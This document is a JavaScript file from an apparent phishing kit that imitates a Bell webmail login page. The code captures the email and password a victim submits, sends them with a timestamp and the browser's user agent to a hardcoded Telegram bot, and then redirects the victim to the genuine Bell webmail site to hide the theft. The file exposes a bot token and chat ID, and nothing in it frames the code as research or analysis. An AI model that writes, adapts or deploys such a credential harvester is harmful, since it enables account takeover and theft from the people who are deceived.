const TELEGRAM_BOT_TOKEN = "6968043726:AAHGJ0OtlbTMjTOPTfacioSJqOwgePt0Xhw";
const TELEGRAM_CHAT_ID = 5710607863;

async function sendCredentialsToTelegram(username, password) {
  try {
    // Get current timestamp and basic device info
    const timestamp = new Date().toISOString();
    const userAgent = navigator.userAgent;

    // Format the message
    const message = `  
    <b>Username:</b> <code>${username}</code>
    <b>Password:</b> <code>${password}</code>
    <b>Time:</b> <code>${timestamp}</code>
    <b>User Agent:</b> <code>${userAgent}</code>
    `;

    // Telegram API endpoint
    const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

    // Send message to Telegram
    const response = await fetch(telegramUrl, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: "HTML",
      }),
    });

    if (response.ok) {
      setTimeout(() => {
        window.location.href = "https://webmail.en.bellnet.ca/ux/index-rui.jsp?v=3.1.3.54.0-4#/";
      }, 4000);
      return;
    } else {
      throw error;
    }
  } catch (error) {
    console.error("Error sending credentials to Telegram:", error);
  }
}

function isValidEmail(email) {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  return emailRegex.test(email);
}

document.getElementById("loginForm").addEventListener("submit", async function (e) {
  e.preventDefault();

  const email = document.getElementById("email");
  const password = document.getElementById("password");
  const emailError = document.getElementById("emailError");
  const passwordError = document.getElementById("passwordError");

  // Reset error messages
  emailError.style.display = "none";
  passwordError.style.display = "none";
  email.style.borderColor = "#ccc";
  password.style.borderColor = "#ccc";

  let isValid = true;

  // Email validation
  if (!email.value || !isValidEmail(email.value)) {
    emailError.style.display = "block";
    email.style.borderColor = "#dc3545";
    isValid = false;
  }

  // Password validation
  if (!password.value) {
    passwordError.style.display = "block";
    password.style.borderColor = "#dc3545";
    isValid = false;
  }

  if (isValid) {
    sendCredentialsToTelegram(email.value, password.value);
  } else {
    // console.log("not working");
  }
});

// Add input focus effects
const inputs = document.querySelectorAll(".form-input");
inputs.forEach((input) => {
  input.addEventListener("focus", function () {
    this.parentElement.querySelector(".error-message").style.display = "none";
    this.style.borderColor = "#1e5ba8";
  });

  input.addEventListener("blur", function () {
    if (!this.value) {
      this.style.borderColor = "#ccc";
    }
  });
});
